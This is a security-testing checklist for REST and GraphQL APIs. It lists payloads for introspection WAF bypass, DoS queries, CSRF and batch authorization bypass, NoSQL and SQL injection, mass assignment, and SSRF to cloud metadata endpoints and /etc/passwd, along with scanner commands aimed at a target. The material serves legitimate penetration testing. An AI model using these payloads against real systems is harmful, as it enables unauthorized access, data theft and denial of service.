# REST + GraphQL Deep Testing

## GraphQL Security Testing Complete Checklist

### Introspection Probing (three-level fallback)

```graphql
# Level 1 — standard introspection
{ __schema { queryType { name } mutationType { name } types { name fields { name type { name } } } } }

# Level 2 — minimal introspection (bypass WAF)
{ __schema { types { name } } }

# Level 3 — smallest probe
{ __type(name: "Query") { name } }
```

### DoS Attack Vectors

```graphql
# Alias overload
query { a1: __typename a2: __typename ... a100: __typename }

# Batched query overload
[query1, query2, ..., query10]

# Circular query
query { __schema { types { fields { type { fields { type { fields { name } } } } } } } }

# Directive overload
query { __typename @skip(if: false) @include(if: true) ... }
```

### Authorization Testing

```graphql
# GET mutation (CSRF)
GET /graphql?query=mutation+{+deleteUser(id:1)+}

# Batch query auth bypass
[
  { "query": "query { me { id } }" },
  { "query": "mutation { deleteUser(id: 2) }" }
]
```

## REST API Deep Testing

### Method Manipulation Matrix

| Endpoint | GET | POST | PUT | PATCH | DELETE | OPTIONS |
|------|-----|------|-----|-------|--------|---------|
| /users | ✓ accessible | test unauthorized creation | test bulk overwrite | test field injection | test cascading delete | information leak |
| /users/me | baseline | — | test self privilege escalation | test field appending | test self deletion | — |

### Parameter Injection

```json
// NoSQL injection
{"username": {"$gt": ""}, "password": {"$ne": ""}}

// Mass assignment
{"email": "user@example.com", "role": "admin", "isAdmin": true}

// Parameter pollution
GET /api/users?role=user&role=admin

// JSON array injection
{"ids": [1, 2, 3]} → {"ids": ["1 UNION SELECT ..."]}
```

### SSRF via API

```
Common SSRF parameters: webhook_url, callback_url, avatar_url, import_url, 
                redirect_uri, file_url, proxy_url, image_url
Test: http://169.254.169.254/latest/meta-data/ (AWS)
      http://metadata.google.internal/ (GCP)
      file:///etc/passwd
```

## Automation Toolchain

### Vespasian (traffic-driven spec generation)

```bash
# Crawl from a headless browser
vespasian crawl --url https://target.com --depth 3

# Import from Burp/HAR
vespasian import --file traffic.har

# Export OpenAPI 3.0 + GraphQL SDL
vespasian export --format openapi3 --output api-spec.yaml
```

### Entropy (LLM attack generation)

```bash
# Spec-based automated testing
entropy --spec api-spec.yaml --live --persona all

# Five concurrent personas:
# - malicious_insider: IDOR/mass assignment/privilege escalation
# - bot_swarm: rate-limit bypass/DoS/automated abuse
# - penetration_tester: injection/auth bypass
# - impatient_consumer: race conditions/error handling
# - confused_user: unexpected input/boundary testing

# CI mode
entropy --spec api-spec.yaml --ci --watch
```

### api.sh (8-phase pipeline)

```bash
# Phase 1-3: GraphQL recon → exploit → brute force
./api.sh graphql-recon https://target.com/graphql
./api.sh graphql-exploit https://target.com/graphql

# Phase 4: REST abuse
./api.sh rest-abuse https://target.com/api

# Phase 5: WebSocket
./api.sh ws-test wss://target.com/ws

# Phase 6: SOAP/XXE
./api.sh soap-xxe https://target.com/soap

# Phase 7: rate-limit bypass
./api.sh rate-bypass https://target.com/api

# Phase 8: schema harvesting
./api.sh schema-harvest https://target.com
```

Source: OWASP API Top 10, Praetorian Vespasian, Entropy, FireTail GraphQL
